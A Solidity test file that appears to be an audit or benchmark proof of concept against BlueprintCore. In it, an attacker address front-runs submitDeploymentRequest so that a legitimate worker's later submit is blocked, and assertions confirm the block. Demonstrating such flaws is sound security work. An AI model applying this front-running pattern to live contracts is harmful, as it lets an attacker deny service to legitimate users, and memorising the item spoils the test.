// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_9_L01_r1 is ExhibitHarness {
    function _createOpenRequest(bytes32 pid) internal returns (bytes32 reqId) {
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address worker = address(0xCAFE);
        _attacker(attacker);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        bytes32 reqA = _createOpenRequest(pidA);
        bytes32 reqB = _createOpenRequest(pidB);

        // Baseline: legitimate worker accepts an open request.
        bytes memory dataA =
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, pidA, reqA);
        vm.prank(worker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate submit before attack failed");

        // Miner/attacker self-orders its own submit ahead of the victim's pending tx.
        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(accepted, "attacker submit failed");

        // Victim's fresh legitimate submit for request B is now blocked.
        bytes memory dataB =
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, pidB, reqB);
        vm.prank(worker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "victim submit should be blocked after front-run");
    }
}
